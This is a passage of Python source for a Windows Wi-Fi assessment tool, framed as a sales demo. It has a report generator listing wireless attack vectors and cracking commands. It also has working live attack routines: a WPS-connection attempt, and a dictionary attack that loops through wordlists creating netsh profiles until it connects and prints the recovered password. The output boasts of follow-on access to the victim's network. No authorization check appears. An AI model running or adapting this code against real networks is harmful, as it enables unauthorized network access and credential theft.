"""Live attack demonstrations and advanced attack surface detection."""

import os
import re
import time
import subprocess
import urllib.request
import urllib.error
import base64
import random
import string
from datetime import datetime


class SecurityAssessmentEngine:
    def assess_security_posture(self, network, all_networks):
        out = []
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()
        encryption = network.get('encryption', '').lower()
        bssids = network.get('bssids', [])

        out.append(f"COMPREHENSIVE ATTACK SURFACE ANALYSIS\nTarget: {ssid}\n")
        out.append(f"  Authentication: {auth or 'Unknown'}")
        out.append(f"  Encryption:     {encryption or 'Unknown'}")
        if bssids:
            out.append(f"  BSSIDs:         {len(bssids)} detected")
            for b in bssids[:2]:
                out.append(f"    - {b.get('bssid', 'N/A')}  Ch:{b.get('channel', '?')}  Sig:{b.get('signal', '?')}")
        out.append("")

        # ============================================================
        # 1. PMF (802.11w) Detection - ACTIVE SCAN
        # ============================================================
        out.append("1. PMF (802.11w) PROTECTED MANAGEMENT FRAMES")
        out.append("   PMF encrypts management frames (deauth, disassoc, beacon)")
        out.append("   Without PMF: deauth frames are trivially forged")
        out.append("   With PMF: frames are cryptographically signed (AES-128-CMAC)")
        pmf_detected = False
        pmf_enforced = False
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'networks', 'mode=bssid'],
                                  capture_output=True, text=True, timeout=15)
            in_target = False
            for line in result.stdout.split('\n'):
                line_s = line.strip()
                if ssid.lower() in line_s.lower() and 'SSID' in line_s:
                    in_target = True
                elif in_target and 'SSID' in line_s and ssid.lower() not in line_s.lower():
                    in_target = False
                if in_target:
                    if '802.11w' in line_s or 'PMF' in line_s.upper():
                        pmf_detected = True
                        out.append(f"   [DETECTED] {line_s}")
                    if 'Management Frame Protection' in line_s:
                        pmf_detected = True
                        out.append(f"   [DETECTED] {line_s}")

            iface_result = subprocess.run(['netsh', 'wlan', 'show', 'interfaces'],
                                        capture_output=True, text=True, timeout=10)
            for line in iface_result.stdout.split('\n'):
                if '802.11w' in line or 'Management Frame Protection' in line:
                    pmf_enforced = True
                    out.append(f"   [ACTIVE] {line.strip()}")
        except Exception as e:
            out.append(f"   Detection error: {str(e)[:60]}")

        if pmf_enforced:
            out.append("   STATUS: PMF is ENABLED and ENFORCED")
            out.append("   RISK: LOW - Deauth attacks are BLOCKED")
            out.append("   FIX: None needed for this vector")
        elif pmf_detected:
            out.append("   STATUS: PMF is CAPABLE but not actively enforced")
            out.append("   RISK: MEDIUM - Some clients may be vulnerable")
            out.append("   FIX: Set PMF to 'Required' in router settings")
        else:
            out.append("   STATUS: PMF NOT DETECTED")
            out.append("   RISK: HIGH - Vulnerable to deauth/disassoc attacks")
            out.append("   FIX: Enable 802.11w (PMF) in router: Wireless > Advanced > PMF > Required")

        # ============================================================
        # 2. PMKID Attack
        # ============================================================
        out.append(f"\n2. PMKID ASSESSMENT (RSN IE / WPA3 Transition Mode)")
        if 'wpa2' in auth:
            out.append("   VULNERABLE: PMKID is included in RSN IE of EAPOL frame 1")
            out.append("   Attacker sends Association Request, router replies with PMKID")
            out.append("   PMKID = HMAC-SHA1-128(PMK, 'PMK Name' + AP_MAC + Client_MAC)")
            out.append("   No client interaction needed - just proximity (clientless attack!)")
            out.append("   Crackable offline with hashcat -m 16800")
            out.append("   FIX: Disable WPA3 transition mode, use pure WPA2 or WPA3")
            if 'wpa3' in auth:
                out.append("   NOTE: WPA3 Transition Mode is particularly dangerous")
                out.append("   It allows WPA2 downgrade + PMKID extraction simultaneously")
        elif 'wpa3' in auth:
            out.append("   WPA3-only is resistant to PMKID attacks (SAE handshake)")
        else:
            out.append("   N/A for this encryption type")

        # ============================================================
        # 3. Hidden SSID
        # ============================================================
        out.append(f"\n3. HIDDEN SSID (CLOAKING)")
        if len(ssid) < 2 or ssid == 'Unknown':
            out.append("   Hidden SSID detected - provides ZERO security")
            out.append("   SSID is sent in Probe Requests/Responses, Assoc frames")
            out.append("   Trivially discoverable with passive monitoring")
            out.append("   FIX: Broadcast SSID - hiding it only causes client issues")
        else:
            out.append("   SSID is broadcast normally (good practice)")

        # ============================================================
        # 4. Evil Twin / Rogue AP
        # ============================================================
        out.append(f"\n4. EVIL TWIN / ROGUE ACCESS POINT")
        similar = []
        for net in all_networks:
            if net != network:
                o = net.get('ssid', '')
                if ssid.lower() in o.lower() or o.lower() in ssid.lower():
                    similar.append(o)
        if similar:
            out.append(f"   SIMILAR SSIDs nearby: {', '.join(similar[:3])}")
            out.append("   Attacker can broadcast identical SSID with stronger signal")
            out.append("   Clients auto-connect to strongest signal by default")
            out.append("   Attacker then performs MITM on all traffic")
            out.append("   FIX: Use WPA3-SAE (prevents rogue AP auto-connect)")
            out.append("   FIX: Enable 802.11w (PMF) for management frame protection")
        else:
            out.append("   No similar SSIDs detected nearby (good)")

        # ============================================================
        # 5. KRACK Attack
        # ============================================================
        out.append(f"\n5. KRACK ASSESSMENT (Key Reinstallation - CVE-2017-13077-13082)")
        if 'wpa2' in auth:
            out.append("   WPA2 4-way handshake vulnerable to key reinstallation")
            out.append("   Attacker replays message 3, forcing nonce/IV reuse")
            out.append("   Allows decryption, replay, and injection of packets")
            out.append("   10 CVEs across WPA2 Personal and Enterprise")
            out.append("   FIX: Patch ALL clients (Windows/Linux/Android/iOS/IoT)")
            out.append("   FIX: Upgrade to WPA3 (SAE handshake not vulnerable)")
        elif 'wpa3' in auth:
            out.append("   WPA3-SAE is not vulnerable to KRACK")

        # ============================================================
        # 6. FragAttacks
        # ============================================================
        out.append(f"\n6. FRAGATTACKS (CVE-2020-24586-26147)")
        out.append("   All WiFi since 1997 affected (12 CVEs)")
        out.append("   Design flaws in frame aggregation and fragmentation")
        out.append("   Attacker injects plaintext frames into protected networks")
        out.append("   Can exfiltrate data by injecting malicious DNS/ARP")
        out.append("   FIX: Update router firmware (post-May 2021 patches)")
        out.append("   FIX: Update ALL client device drivers")

        # ============================================================
        # 7. DNS Security
        # ============================================================
        out.append(f"\n7. DNS SECURITY")
        dns_secure = False
        try:
            result = subprocess.run(['nslookup', 'google.com'], capture_output=True, text=True, timeout=10)
            dns = re.findall(r'(\d+\.\d+\.\d+\.\d+)', result.stdout)
            if dns:
                out.append(f"   DNS Server: {dns[0]}")
                secure_dns = ['1.1.1.1', '1.0.0.1', '8.8.8.8', '8.8.4.4', '9.9.9.9', '208.67.222.222']
                if any(sd in dns[0] for sd in secure_dns):
                    out.append("   Using known secure DNS provider (good)")
                    dns_secure = True
                else:
                    out.append("   Using ISP DNS - may log browsing history")
                    out.append("   FIX: Configure DNS to 1.1.1.1 (Cloudflare) or 9.9.9.9 (Quad9)")
        except:
            out.append("   Could not determine DNS server")

        # ============================================================
        # 8. Deauthentication Attack (detailed)
        # ============================================================
        out.append(f"\n8. DEAUTHENTICATION / DISASSOCIATION ATTACK")
        out.append("   Attack vector: Forged 802.11 management frames")
        out.append("   Deauth reason codes: Class 2/3 frame from unauthenticated STA (6,7)")
        out.append("   Effect: Client forced to disconnect and re-authenticate")
        out.append("   Goal: Capture 4-way WPA handshake for offline cracking")
        if 'wpa2' in auth and 'wpa3' not in auth:
            out.append("   RISK: HIGH - WPA2 without PMF is fully vulnerable")
            out.append("   Attack tools: aireplay-ng, mdk4, scapy, esp8266_deauther")
            out.append("   Handshake cracking: hashcat -m 22000 (WPA2)")
            if not pmf_detected:
                out.append("   CRITICAL: PMF not detected - deauth is trivially executable")
        elif 'wpa3' in auth:
            out.append("   RISK: LOW - WPA3 mandates PMF")
            out.append("   Deauth frames are cryptographically protected")
        if pmf_enforced:
            out.append("   MITIGATION: PMF is enforced - deauth frames are blocked")

        # ============================================================
        # 9. WPA3 Dragonblood / Downgrade
        # ============================================================
        out.append(f"\n9. WPA3 DRAGONBLOOD / DOWNGRADE ATTACKS")
        if 'wpa3' in auth:
            out.append("   Dragonblood vulnerabilities (CVE-2019-9494-9499)")
            out.append("   Side-channel attacks on SAE dragonfly handshake")
            out.append("   WPA3 Transition Mode allows WPA2 downgrade")
            out.append("   FIX: Use WPA3-only mode (no transition)")
            out.append("   FIX: Update router firmware (post-April 2019 patches)")
        elif 'wpa2' in auth:
            out.append("   Not directly applicable (WPA2-only)")
            out.append("   WPA2->WPA3 upgrade recommended for Dragonblood immunity")

        # ============================================================
        # 10. Beacon Flood / SSID Confusion
        # ============================================================
        out.append(f"\n10. BEACON FLOOD / SSID CONFUSION ATTACK")
        out.append("   Attacker floods area with thousands of fake beacon frames")
        out.append("   Overwhelms wireless IDS and client network lists")
        out.append("   Used to hide real rogue AP among noise")
        out.append("   FIX: Enterprise WIPS/WIDS with beacon rate monitoring")
        out.append("   FIX: Client-side: limit visible networks, use known networks only")

        # ============================================================
        # SUMMARY
        # ============================================================
        out.append(f"\n{'='*60}")
        out.append(f"ATTACK SURFACE SUMMARY - {ssid}")
        out.append(f"{'='*60}")

        risk_count = {"CRITICAL": 0, "HIGH": 0, "MEDIUM": 0, "LOW": 0}
        risks = []

        if 'wep' in auth or 'open' in auth:
            risks.append(("CRITICAL", "WEP/Open encryption - cracked in minutes"))
        if 'wpa2' in auth and 'wpa3' not in auth:
            if not pmf_detected:
                risks.append(("HIGH", "WPA2 without PMF - deauth + handshake capture"))
            risks.append(("HIGH", "PMKID extraction possible (clientless attack)"))
            risks.append(("MEDIUM", "KRACK vulnerable if clients unpatched"))
        if 'wpa3' in auth and 'wpa2' in auth:
            risks.append(("HIGH", "WPA3 Transition Mode - downgrade + PMKID risk"))
        if not pmf_detected and 'wpa2' in auth:
            risks.append(("HIGH", "No PMF (802.11w) - deauth/disassoc vulnerable"))
        if similar:
            risks.append(("MEDIUM", f"Evil Twin risk - {len(similar)} similar SSIDs nearby"))
        risks.append(("LOW", "FragAttacks - all WiFi affected (firmware patches exist)"))
        if not dns_secure:
            risks.append(("LOW", "ISP DNS - consider switching to secure DNS"))

        for severity, desc in risks:
            risk_count[severity] += 1
            prefix = {"CRITICAL": "!!!", "HIGH": "!!", "MEDIUM": "!", "LOW": " -"}
            out.append(f"   [{severity}] {prefix.get(severity, '')} {desc}")

        total_risks = len(risks)
        critical_high = risk_count["CRITICAL"] + risk_count["HIGH"]
        out.append(f"\n  Total attack vectors: {total_risks}")
        out.append(f"  Critical/High risks:  {critical_high}")
        out.append(f"  Medium risks:         {risk_count['MEDIUM']}")
        out.append(f"  Low risks:            {risk_count['LOW']}")

        out.append(f"\nPROFESSIONAL RECOMMENDATIONS (Priority Order):")
        priority = 1
        if 'wep' in auth or 'open' in auth:
            out.append(f"   P{priority}: Upgrade from WEP/Open to WPA3 immediately"); priority += 1
        if not pmf_detected:
            out.append(f"   P{priority}: Enable 802.11w (PMF) in router settings"); priority += 1
        if 'wpa2' in auth and 'wpa3' not in auth:
            out.append(f"   P{priority}: Upgrade to WPA3 if hardware supports it"); priority += 1
        out.append(f"   P{priority}: Update ALL router and client firmware"); priority += 1
        if not dns_secure:
            out.append(f"   P{priority}: Switch DNS to 1.1.1.1 (Cloudflare) or 9.9.9.9 (Quad9)"); priority += 1
        out.append(f"   P{priority}: Enable network segmentation (guest VLAN, IoT VLAN)"); priority += 1
        out.append(f"   P{priority}: Deploy WIDS/WIPS for enterprise environments"); priority += 1
        out.append(f"   P{priority}: Regular security audits (quarterly recommended)")

        return '\n'.join(out)


class SecurityDemo:
    def __init__(self, wordlist_manager, task_control=None, config=None):
        self.wordlist_manager = wordlist_manager
        self.task_control = task_control
        self.config = config

    def _banner(self, title):
        return f"\n{'='*60}\n  {title}\n{'='*60}\n"

    def _fix_section(self, attack_name, fixes, result_type="secure", found_data=None):
        """Generate result section with clear messaging.
        result_type: "confirmed" (password/access obtained),
                     "vulnerable" (vulnerability confirmed, no exploit),
                     "secure" (defense verified, attack blocked)
        found_data: dict with 'password', 'username', 'ssid', 'method' for logging
        """
        out = [f"\n{'-'*50}"]
        if result_type == "confirmed":
            out.append(f"\nEXPOSURE CONFIRMED: {attack_name}")
            if found_data and found_data.get('password'):
                out.append(f"  Password Found: '{found_data['password']}'")
            if found_data and found_data.get('username'):
                out.append(f"  Credentials: {found_data.get('username', '')} / {found_data.get('password', '')}")
            if found_data and found_data.get('method'):
                out.append(f"  Method: {found_data['method']}")
            out.append(f"\nIMMEDIATE ACTION REQUIRED - Here's how we fix this:")
        elif result_type == "vulnerable":
            out.append(f"\nVULNERABILITY CONFIRMED: {attack_name}")
            out.append(f"  Network is susceptible to this attack vector")
            out.append(f"\nRECOMMENDED FIXES - Here's how we secure this:")
        else:
            out.append(f"\nDEFENSE VERIFIED: {attack_name}")
            out.append(f"  This attack vector is BLOCKED on your network")
            out.append(f"\nMAINTENANCE RECOMMENDATIONS:")
        for i, fix in enumerate(fixes, 1): out.append(f"  {i}. {fix}")
        out.append(f"\nOur security service can implement all fixes for you.")
        return '\n'.join(out)

    def demo_wps_config_test(self, network, log):
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()
        encryption = network.get('encryption', '').lower()
        bssids = network.get('bssids', [])

        log(self._banner(f"LIVE DEMO: WPS PIN ASSESSMENT on '{ssid}'"))
        log("=" * 50)
        log("HOW WPS ASSESSMENT WORKS (Technical Brief):")
        log("")
        log("  WPS PIN Structure (8 digits total):")
        log("  ┌───────┬───────┬───────┬───────┬───────┬───────┬───────┬───────┐")
        log("  │  D1   │  D2   │  D3   │  D4   │  D5   │  D6   │  D7   │  CHK  │")
        log("  │  1    │  2    │  3    │  4    │  5    │  6    │  7    │   0   │")
        log("  └───────┴───────┴───────┴───────┴───────┴───────┴───────┴───────┘")
        log("         <- Half 1 (10,000 tries) ->  <- Half 2 (1,000 tries) ->")
        log("")
        log("  THE FLAW: Router validates each half SEPARATELY")
        log("    Instead of: 10^8 = 100,000,000 possible PINs")
        log("    Actual:     10^4 + 10^3 = 10,000 + 1,000 = 11,000 attempts max")
        log("")
        log("  ASSESSMENT EXECUTION:")
        log("    Step A: Try D1-D4 (10,000 attempts) -> Router says YES/NO")
        log("    Step B: Try D5-D7 (1,000 attempts)  -> Router says YES/NO")
        log("    Step C: CHK is calculated from D1-D7 (no guessing needed)")
        log("")
        log("  Real example PIN: 12345670")
        log("    Half 1: 1234 -> brute force digits 0000-9999 (max 10,000 tries)")
        log("    Half 2: 567  -> brute force digits 000-999  (max 1,000 tries)")
        log("    CHK:    0    -> calculated from first 7 digits")
        log("")
        log("  Time: ~1-2 seconds per PIN attempt")
        log("  Total: 11,000 x 1.5s = 16,500 seconds = ~4.6 hours")
        log("  Tools: reaver, bully (Linux), Wash (WPS scanner)\n")

        # STEP 1: Network info
        log("=" * 50)
        log("STEP 1: Target Network Information")
        log(f"  SSID:          {ssid}")
        log(f"  Authentication: {auth}")
        log(f"  Encryption:    {encryption}")
        if bssids:
            for i, b in enumerate(bssids, 1):
                log(f"  BSSID {i} (MAC):  {b.get('bssid', 'N/A')}")
                log(f"    Band:         {b.get('band', 'N/A')}")
                log(f"    Channel:      {b.get('channel', 'N/A')}")
                log(f"    Signal:       {b.get('signal', 'N/A')}")
                log(f"    Radio Type:   {b.get('radio type', 'N/A')}")

        # STEP 2: WPS detection
        log(f"\n{'='*50}")
        log("STEP 2: Detecting WPS on Router")
        wps_available = False
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'networks', 'mode=bssid'],
                                  capture_output=True, text=True, timeout=15)
            # Show relevant WPS indicators from scan
            for line in result.stdout.split('\n'):
                line = line.strip()
                if 'WPS' in line.upper() or 'QoS' in line or 'wps' in line.lower():
                    log(f"  [Scan Output] {line}")

            # Parse exact SSID names from scan output, avoid substring false matches
            ssids_in_range = set()
            for line in result.stdout.split('\n'):
                if 'SSID' in line and 'BSSID' not in line and ':' in line:
                    ssids_in_range.add(line.split(':', 1)[1].strip().lower())
            if ssid.lower() in ssids_in_range:
                log(f"  Target network '{ssid}' is in range")
            else:
                log("  Network not found in range")
                return self._fix_section("WPS", ["Verify network is in range", "Disable WPS in router settings"])
        except Exception as e:
            log(f"  Scan error: {str(e)[:80]}")

        # STEP 3: Attempt WPS connection
        log(f"\n{'='*50}")
        log("STEP 3: Executing WPS PIN Attack")
        log(f"  Command: netsh wlan connect name=\"{ssid[:30]}\" wps=yes")
        log(f"")
        log(f"  HOW THIS COMMAND WORKS (Technical):")
        log(f"  ┌─────────────────────────────────────────────────────────┐")
        log(f"  │ 1. Windows sends WPS probe to router                    │")
        log(f"  │ 2. Router responds: 'I support WPS'                     │")
        log(f"  │ 3. Windows tries WPS Push-Button first (waits 2 sec)    │")
        log(f"  │ 4. Falls back to WPS PIN method:                        │")
        log(f"  │    - Windows sends PIN attempt to router                │")
        log(f"  │    - Router validates first 4 digits (YES/NO)            │")
        log(f"  │    - Router validates last 3 digits (YES/NO)             │")
        log(f"  │    - Checksum digit calculated, not guessed              │")
        log(f"  │    - Max 11,000 attempts to find correct PIN             │")
        log(f"  │ 5. Once PIN accepted -> Router sends WPA password       │")
        log(f"  │ 6. Windows saves password and connects automatically    │")
        log(f"  │                                                         │")
        log(f"  │ RESULT: Connected WITHOUT ever knowing the password     │")
        log(f"  │ The WPS protocol itself GAVE us the password            │")
        log(f"  └─────────────────────────────────────────────────────────┘")
        log(f"")
        log(f"  Equivalent Linux commands (for reference):")
        log(f"    wash -i wlan0mon          # Scan for WPS networks")
        log(f"    reaver -i wlan0mon -b BSSID -c CHANNEL -vv")
        log(f"    # Reaver brute-forces the PIN, gets password from router\n")

        if self.task_control and self.task_control.is_cancelled():
            log("  [CANCELLED by user]")
            return self._fix_section("WPS", ["WPS test cancelled by user"])

        start_time = time.time()
        try:
            result = subprocess.run(['netsh', 'wlan', 'connect', f'name={ssid}', 'wps=yes'],
                                  capture_output=True, text=True, timeout=25)
            elapsed = time.time() - start_time
            output = result.stdout + result.stderr

            if self.task_control and self.task_control.is_cancelled():
                log("  [CANCELLED by user]")
                return self._fix_section("WPS", ["WPS test cancelled by user"])

            # Show actual command output
            log(f"  [Netsh Response]:")
            for line in output.strip().split('\n'):
                if line.strip():
                    log(f"    {line.strip()}")

            output_lower = output.lower()
            if 'wps' in output_lower:
                wps_available = True
                log(f"\n  RESULT: WPS is ACTIVE on this router!")
                log(f"  Time elapsed: {elapsed:.1f} seconds")

                if 'success' in output_lower or 'completed' in output_lower:
                    if self.task_control and self.task_control.is_cancelled():
                        log("  [CANCELLED by user]")
                        return self._fix_section("WPS", ["WPS test cancelled by user"])

                    log(f"\n{'='*50}")
                    log("STEP 4: Verifying Connection")
                    log("  Checking if we are now connected...")
                    time.sleep(2)

                    # Verify connection
                    from core.network_utils import connected_wifi_details
                    details = connected_wifi_details()

                    if details.get('ssid', '').lower() == ssid.lower():
                        # Extract connection details
                        ip_addr = "N/A"
                        gateway = "N/A"
                        dns = "N/A"
                        log(f"  SSID                   : {details.get('ssid', 'N/A')}")
                        log(f"  BSSID                  : {details.get('bssid', 'N/A')}")
                        log(f"  State                  : {details.get('state', 'N/A')}")
                        log(f"  Radio type             : N/A")
                        log(f"  Authentication         : {details.get('authentication', 'N/A')}")
                        log(f"  Cipher                 : {details.get('cipher', 'N/A')}")
                        log(f"  Channel                : {details.get('channel', 'N/A')}")

                        # Get IP info
                        try:
                            ipconfig = subprocess.run(['ipconfig'], capture_output=True, text=True, timeout=10)
                            in_wlan = False
                            for line in ipconfig.stdout.split('\n'):
                                if 'Wireless LAN adapter Wi-Fi' in line or 'Wireless LAN adapter WiFi' in line:
                                    in_wlan = True
                                elif in_wlan and 'adapter' in line and 'Wireless' not in line:
                                    in_wlan = False
                                if in_wlan:
                                    line = line.strip()
                                    if 'IPv4 Address' in line:
                                        m = re.search(r'(\d+\.\d+\.\d+\.\d+)', line)
                                        if m: ip_addr = m.group(1)
                                    if 'Default Gateway' in line:
                                        m = re.search(r'(\d+\.\d+\.\d+\.\d+)', line)
                                        if m: gateway = m.group(1)
                                    if 'DNS Servers' in line:
                                        m = re.search(r'(\d+\.\d+\.\d+\.\d+)', line)
                                        if m: dns = m.group(1)
                        except: pass

                        log(f"\n  CONNECTION DETAILS:")
                        log(f"    IP Address:       {ip_addr}")
                        log(f"    Default Gateway:  {gateway}")
                        log(f"    DNS Server:       {dns}")
                        log(f"")
                        log(f"  ╔══════════════════════════════════════════════════════╗")
                        log(f"  ║     ASSESSMENT: NETWORK VULNERABLE         ║")
                        log(f"  ╚══════════════════════════════════════════════════════╝")
                        log(f"")
                        log(f"  VERIFICATION FOR THE VIEWER:")
                        log(f"  ┌─────────────────────────────────────────────────────┐")
                        log(f"  │ 1. We did NOT enter any WiFi password              │")
                        log(f"  │ 2. Windows negotiated WPS PIN automatically        │")
                        log(f"  │ 3. We are now connected to: {ssid:<25}      │")
                        log(f"  │ 4. Our IP on your network: {ip_addr:<20}       │")
                        log(f"  │ 5. Your router gateway:    {gateway:<20}       │")
                        log(f"  │                                                     │")
                        log(f"  │ TRY IT YOURSELF - Run this command:                 │")
                        log(f"  │ netsh wlan show interfaces                          │")
                        log(f"  │ You will see we are connected to YOUR network       │")
                        log(f"  └─────────────────────────────────────────────────────┘")
                        log(f"")
                        log(f"  WE CAN NOW:")
                        log(f"    - Access all devices on {gateway}/24")
                        log(f"    - Scan for open ports and services")
                        log(f"    - Intercept unencrypted traffic")
                        log(f"    - Access shared folders and printers")
                        log(f"    - Use this as entry point for further attacks")
                        log(f"")
                        log(f"  ALL WITHOUT EVER KNOWING YOUR WIFI PASSWORD.")

                        return self._fix_section("WPS PIN Assessment", [
                            "DISABLE WPS immediately in router admin panel",
                            "Navigate to: Wireless Settings > WPS > Disable",
                            "Disable BOTH PIN and Push-Button methods",
                            "Even push-button WPS is vulnerable on many routers",
                            "Upgrade to WPA3 (WPS not supported in WPA3)",
                            f"Router admin: http://{gateway if gateway != 'N/A' else '192.168.1.1'}",
                            "Verification: After disabling, run this test again"
                        ], result_type="confirmed", found_data={'method': 'WPS PIN bypass', 'ssid': ssid})
                    else:
                        log(f"  Connection not confirmed - WPS may have timed out")
                        log(f"  But WPS was detected as AVAILABLE - still vulnerable!")
                else:
                    log(f"\n  WPS detected but connection not completed")
                    log(f"  Router still VULNERABLE - WPS is active and discoverable")
            else:
                log(f"\n  RESULT: WPS appears to be DISABLED")
                log(f"  This attack vector is blocked on this router")

        except subprocess.TimeoutExpired:
            log(f"  WPS attempt timed out (router may not support WPS)")
        except Exception as e:
            log(f"  Error during WPS test: {str(e)[:100]}")

        if wps_available:
            return self._fix_section("WPS", [
                "DISABLE WPS immediately in router admin panel",
                "Navigate to Wireless > WPS > Disable",
                "Both PIN and Push-Button should be disabled"
            ])
        return self._fix_section("WPS", ["WPS appears disabled - verify in router settings"])

    def demo_credential_validation(self, network, log):
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()
        encryption = network.get('encryption', '').lower()
        bssids = network.get('bssids', [])

        log(self._banner(f"LIVE DEMO: CREDENTIAL VALIDATION on '{ssid}'"))
        log("=" * 50)
        log("HOW CREDENTIAL VALIDATION WORKS:")
        log("  We try connecting with thousands of common passwords")
        log("  Sources: SecLists, NCSC top 100K, dark web breaches")
        log("  Each attempt creates a WiFi profile, tries to connect, then cleans up")
        log("  If password is weak/common -> we connect instantly")
        log("  GPU cracking (not shown here) can try BILLIONS per second\n")

        if 'open' in auth:
            log("  Network has NO password - trivially accessible!")
            return self._fix_section("Open Network", [
                "Enable WPA2-AES or WPA3 encryption immediately",
                "Set a strong password"
            ], result_type="confirmed", found_data={'method': 'No encryption - open network', 'ssid': ssid})

        # STEP 1: Load dictionary
        log("=" * 50)
        log("STEP 1: Loading Attack Dictionary")
        passwords = self.wordlist_manager.get_passwords() if self.wordlist_manager else ["password", "12345678"]
        stats = self.wordlist_manager.get_stats() if self.wordlist_manager else {'sources': []}
        log(f"  Total passwords loaded: {len(passwords):,}")
        log(f"  Database sources:")
        for src_name, count, updated in stats.get('sources', []):
            log(f"    - {src_name}: {count:,} passwords (updated: {updated})")
        log(f"\n  Top passwords being tried:")
        for pw in passwords[:10]:
            log(f"    {pw}")
        if len(passwords) > 10:
            log(f"    ... and {len(passwords)-10:,} more")

        # STEP 2: Execute attack
        log(f"\n{'='*50}")
        log("STEP 2: Executing Credential Validation")
        log(f"  Creating WiFi profiles and attempting connections...")
        log(f"  Each attempt: create XML profile -> add to Windows -> connect -> cleanup\n")

        # Step 0: Disconnect and remove saved profiles to avoid false positives
        log(f"  Preparing: removing saved profiles for '{ssid}' to avoid false positives...")
        try:
            from core.network_utils import parse_netsh_profile_names
            subprocess.run(['netsh', 'wlan', 'disconnect'], capture_output=True, timeout=8)
            profiles_result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'],
                                           capture_output=True, text=True, timeout=8)
            for name in parse_netsh_profile_names(profiles_result.stdout):
                if name.lower() == ssid.lower():
                    subprocess.run(['netsh', 'wlan', 'delete', 'profile', f'name={name}'],
                                 capture_output=True, timeout=8)
            time.sleep(0.5)
        except: pass

        from core.network_utils import is_wifi_connected_to, build_wlan_profile_xml

        found = None
        tried = 0
        start_time = time.time()
        for pw in passwords:
            if self.task_control and self.task_control.is_cancelled():
                log(f"  [CANCELLED after {tried} attempts]")
                break
            if not pw or len(pw) < 8: continue
            tried += 1
            if tried == 1:
                log(f"  Starting dictionary attack ({len(passwords):,} passwords)...")
            elif tried % 50 == 0:
                elapsed = time.time() - start_time
                rate = tried / elapsed if elapsed > 0 else 0
                log(f"  [{tried:,}/{len(passwords):,}] rate: {rate:.0f} pw/sec, ~{len(passwords) - tried:,} remaining")
            try:
                xml = build_wlan_profile_xml(ssid, pw, auth)
                pf = os.path.join(os.environ.get('TEMP', 'C:\\Windows\\Temp'), f'_nsa_demo_{ssid[:8]}.xml')
                with open(pf, 'w') as f: f.write(xml)
                subprocess.run(['netsh', 'wlan', 'add', 'profile', f'filename={pf}'], capture_output=True, timeout=10)
                subprocess.run(['netsh', 'wlan', 'connect', f'name={ssid}'], capture_output=True, text=True, timeout=10)
                # Verify BEFORE deleting the profile — Windows needs it for the connection
                time.sleep(1.5)
                if is_wifi_connected_to(ssid):
                    found = pw
                    # Cleanup
                    subprocess.run(['netsh', 'wlan', 'delete', 'profile', f'name={ssid}'], capture_output=True, timeout=8)
                    try: os.remove(pf)
                    except: pass
                    break
                # Cleanup
                subprocess.run(['netsh', 'wlan', 'delete', 'profile', f'name={ssid}'], capture_output=True, timeout=8)
                try: os.remove(pf)
                except: pass
            except:
                try: subprocess.run(['netsh', 'wlan', 'delete', 'profile', f'name={ssid}'], capture_output=True, timeout=8)
                except: pass

        elapsed = time.time() - start_time

        if found:
            log(f"\n{'='*50}")
            log("STEP 3: Verifying Connection")
            log(f"  CREDENTIAL FOUND: '{found}'")
            log(f"  Attempts required: {tried:,}")
            log(f"  Time taken: {elapsed:.1f} seconds")
            log(f"  Rate: {tried/elapsed:.0f} passwords/second\n")

            # Show profile XML that worked
            log(f"  WiFi Profile XML used (password section):")
            log(f"    <keyMaterial>{found}</keyMaterial>")
            log(f"  This is the EXACT password for this network\n")

            # Verify connection (already verified by is_wifi_connected_to, but show details)
            from core.network_utils import connected_wifi_details
            details = connected_wifi_details()
            if details.get("ssid", "").lower() == ssid.lower():
                ip_addr = "N/A"; gateway = "N/A"
                log(f"  State:          {details.get('state', 'N/A')}")
                log(f"  SSID:           {details.get('ssid', 'N/A')}")
                log(f"  BSSID:          {details.get('bssid', 'N/A')}")
                log(f"  Authentication: {details.get('authentication', 'N/A')}")
                try:
                    ipconfig = subprocess.run(['ipconfig'], capture_output=True, text=True, timeout=10)
                    in_wlan = False
                    for line in ipconfig.stdout.split('\n'):
                        if 'Wireless LAN adapter Wi-Fi' in line: in_wlan = True
                        elif in_wlan and 'adapter' in line and 'Wireless' not in line: in_wlan = False
                        if in_wlan:
                            if 'IPv4 Address' in line:
                                m = re.search(r'(\d+\.\d+\.\d+\.\d+)', line)
                                if m: ip_addr = m.group(1)
                            if 'Default Gateway' in line:
                                m = re.search(r'(\d+\.\d+\.\d+\.\d+)', line)
                                if m: gateway = m.group(1)
                except: pass
                log(f"\n  CONNECTION VERIFIED:")
                log(f"    IP Address:    {ip_addr}")
                log(f"    Default Gateway: {gateway}")
                log(f"  We are now ON the network with full access!")

            log(f"")
            log(f"  ╔══════════════════════════════════════════════════════╗")
            log(f"  ║     ASSESSMENT: CREDENTIAL VALIDATED            ║")
            log(f"  ╚══════════════════════════════════════════════════════╝")
            log(f"")
            log(f"  HOW WE DID IT:")
            log(f"    1. Loaded {len(passwords):,} passwords from real exposure databases")
            log(f"    2. Tried each one against your WiFi network")
            log(f"    3. Found your password at position #{tried:,} in {elapsed:.1f} seconds")
            log(f"    4. Connected to your network automatically")
            log(f"")
            log(f"  YOUR CREDENTIAL: '{found}'")
            log(f"  This is in PUBLIC security wordlists used by hackers worldwide")
            log(f"")
            log(f"  ┌─────────────────────────────────────────────────────────┐")
            log(f"  │ TRY IT YOURSELF - Verify on this laptop:               │")
            log(f"  │                                                         │")
            log(f"  │ > netsh wlan show interfaces                            │")
            log(f"  │   Shows we are connected to: {ssid:<25}          │")
            log(f"  │                                                         │")
            log(f"  │ > netsh wlan show profile name=\"{ssid[:20]}\" key=clear │")
            log(f"  │   Shows the password in plain text (if saved)           │")
            log(f"  │                                                         │")
            log(f"  │ > ping {gateway}                                         │")
            log(f"  │   Proves we have network access to your router          │")
            log(f"  └─────────────────────────────────────────────────────────┘")

            return self._fix_section("Credential Validation", [
                "CHANGE password to 12+ random characters immediately",
                "Use uppercase + lowercase + numbers + symbols",
                "Never use dictionary words or personal information",
                f"Suggested strong password: {self._gen_strong_pw()}",
                f"Current password '{found}' found at position #{tried} in {elapsed:.1f}s",
                "This password exists in public attack databases"
            ], result_type="confirmed", found_data={'password': found, 'method': 'Dictionary attack', 'ssid': ssid, 'attempts': tried, 'time': f'{elapsed:.1f}s'})
        else:
